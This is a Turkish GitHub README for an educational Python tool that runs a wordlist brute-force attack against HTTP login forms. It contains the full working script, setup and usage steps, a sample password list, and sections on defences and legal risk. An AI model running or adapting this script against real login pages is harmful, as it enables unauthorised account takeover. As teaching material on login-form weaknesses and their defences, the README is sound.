# python-http-brute-force

> **UYARI:** Bu proje yalnizca egitim ve akademik arastirma amaciyla gelistirilmistir. Yazar, bu aracin izinsiz sistemlere karsi kullanimi nedeniyle dogabilecek hukuki veya etik sonuclardan hicbir sekilde sorumlu tutulamaz. Yalnizca kendi sahip oldugunuz veya yazili izin aldiginiz sistemlerde kullaniniz.

HTTP form tabanli giris sistemlerinin brute-force saldirilarina karsi ne kadar savunmasiz olduklarini anlamaya yonelik egitim amacli bir Python scriptidir. Siber guvenlik ogrencileri ve arastirmacilari icin yerel test ortamlarinda nasil calistigini gostermek uzere tasarlanmistir.

---

## Icindekiler

- [Proje Hakkinda](#proje-hakkinda)
- [Nasil Calisir](#nasil-calisir)
- [Kurulum](#kurulum)
- [Kullanim](#kullanim)
- [Wordlist Olusturma](#wordlist-olusturma)
- [Kod Aciklamasi](#kod-aciklamasi)
- [Savunma Onlemleri](#savunma-onlemleri)
- [Yasal Uyari](#yasal-uyari)
- [Lisans](#lisans)

---

## Proje Hakkinda

Bu script, HTTP POST istekleri kullanarak bir web giris formuna wordlist tabanli sifre denemesi yapar. Amaci; zayif sifre politikalarinin, rate-limiting eksikliginin ve CAPTCHA korumasi olmayan giris formlarinin gercek dunyada nasil istismar edilebilecegini pratik olarak gostermektir.

Proje kapsaminda ogrenilecek konular:

- Python `requests` kutuphanesi ile HTTP POST istekleri
- Form verisi (Form Data) yapisi ve tarayici DevTools kullanimi
- Brute-force mantiginin temel algoritma yapisi
- HTTP yanit metnine gore basari/basarisizlik tespiti
- Giris formlarini brute-force'a karsi koruma yontemleri

---

## Nasil Calisir

Script, bir `passwords.txt` wordlist dosyasindaki her satiri sirayla deneyerek hedef URL'e HTTP POST istegi gonderir. Her istekten donen yanit metnini kontrol eder; basarisiz giris icin karakteristik anahtar kelimeler bulunamazsa, o sifrenin dogru oldugunu kabul eder ve islem durur.

```
passwords.txt
   |
   v
[Satirlari oku] --> [POST istu gonder] --> [Yanit kontrol et]
                           |                      |
                      Sonraki satir          "failed" / "hatali"
                                             icermiyor mu? --> BASARILI
```

---

## Kurulum

**Gereksinimler:**

- Python 3.x
- `requests` kutuphanesi

**Adimlar:**

```bash
# Repoyu klonla
git clone https://github.com/TurkerAlbayrak/python-http-brute-force.git
cd python-http-brute-force

# Bagimlilik yukle
pip install requests
```

---

## Kullanim

### 1. Yerel test ortami hazirlama

Script yalnizca yerel bir ortamda test edilmek uzere tasarlanmistir. Ornegin XAMPP veya WAMP gibi bir yerel sunucu kurarak uzerinde bir `login.php` sayfasi olusturun.

### 2. Script'i yapilandirma

`http.py` dosyasini acin ve su degiskenleri kendi ortaminiza gore guncelleyin:

```python
url = "http://localhost/login.php"   # Hedef giris formu URL'si
username = "admin"                   # Denenmek istenen kullanici adi
wordlist_file = "passwords.txt"      # Sifre listesinin dosya yolu
```

**Onemli:** Hedef formun hangi alan adlarini kullandigini tarayicinin Gelistirici Araclari (F12 > Network sekmesi) ile dogrulayin. Ornegin:

```python
data = {
    'username': username,   # Formun gercek field adi
    'password': password,   # Formun gercek field adi
    'submit': 'Login'
}
```

### 3. Fonksiyonu aktif etme

Dosyanin en altindaki yorum satirini kaldirun:

```python
# Oncesi (pasif):
# brute_force_web()

# Sonrasi (aktif):
brute_force_web()
```

### 4. Calistirma

```bash
python http.py
```

**Ornek cikti:**

```
[-] Denendi: 123456 -> Basarisiz
[-] Denendi: password -> Basarisiz
[-] Denendi: qwerty -> Basarisiz

[+] BASARILI! Sifre: admin123
```

---

## Wordlist Olusturma

`passwords.txt` dosyasini script ile ayni dizine koyun. Her satir bir sifre denemesini temsil eder:

```
123456
password
admin
qwerty
letmein
admin123
```

Egitim amacli yaygin wordlist kaynaklari: [SecLists](https://github.com/danielmiessler/SecLists), `rockyou.txt` (Kali Linux ile birlikte gelir).

---

## Kod Aciklamasi

```python
import requests

url = "http://localhost/login.php"
username = "admin"
wordlist_file = "passwords.txt"

def brute_force_web():
    try:
        with open(wordlist_file, 'r') as file:
            for line in file:
                password = line.strip()          # Bos karakter temizleme

                data = {
                    'username': username,
                    'password': password,
                    'submit': 'Login'
                }

                response = requests.post(url, data=data)

                # Basarisiz giris metnini kontrol et
                if "failed" not in response.text.lower() and \
                   "hatali" not in response.text.lower():
                    print(f"\n[+] BASARILI! Sifre: {password}")
                    return
                else:
                    print(f"[-] Denendi: {password} -> Basarisiz")

        print("\n[-] Wordlist bitti, dogru sifre bulunamadi.")

    except FileNotFoundError:
        print("[-] Sifre listesi dosyasi bulunamadi.")

# brute_force_web()   <-- Calistirmak icin yorum satirini kaldir
```

**Dikkat edilmesi gereken noktar:** Yanit metnindeki kontrol (`"failed"`, `"hatali"`) hedef sisteme gore degisir. Kendi test ortaminizda hangi metnin donduguunu once manuel olarak dogrulayin, sonra bu kontrol kosulunu guncelleyin.

---

## Savunma Onlemleri

Bu script, asagidaki guvenlk onlemlerinden herhangi biri uygulandigi takdirde etkisiz hale gelir. Gercek dunyada bir giris formunu bu tur saldirilara karsi korumak icin su yontemler kullanilmalidir:

**Rate Limiting:** Belirli bir IP'den gelen art arda basarisiz giris denemelerini sinirlandirin (orn: 5 denemede sonra 30 saniye bloklama).

**Hesap Kilitleme:** Belirli sayida basarisiz girissten sonra hesabi gecici olarak kilitileyin.

**CAPTCHA:** Otomatik istekleri tespit edip engelleyen CAPTCHA mekanizmasi ekleyin.

**Cok Faktorlu Kimlik Dogrulama (MFA):** Sifre dogru olsa bile ek dogrulama adimi ekleyin.

**IP Bazli Kara Liste:** Suphe uyandiran IP adreslerini izleyin ve engelleyin.

**Giris Gunlugu (Login Logging):** Tum giris denemelerini zamanlamali olarak kayit altina alin.

---

## Yasal Uyari

Bu yazilim, yalnizca egitim amacli gelistirilmis ve paylasılmistir.

Bu araciyla yapilan her turlu test, **yalnizca sahibi oldugunuz veya acik yazili izin aldiginiz sistemlerde** gerceklestirilmelidir. Izinsiz sistemlere karsi kullanim; Turkiye Cumhuriyeti Turk Ceza Kanunu'nun 243. ve 244. maddeleri uyarinca, Avrupa Birligi ve Amerika Birlesik Devletleri dahil pek cok yargı bolgesinin yasalarina gore **agir hapis cezasi da dahil olmak uzere ciddi hukuki sonuclar** dogurabilir.

Yazar bu aracin kotüye kullanimi nedeniyle hicbir hukuki veya etik sorumluluk kabul etmemektedir.

---

## Lisans

Bu proje [MIT Lisansi](LICENSE) ile lisanslanmistir.
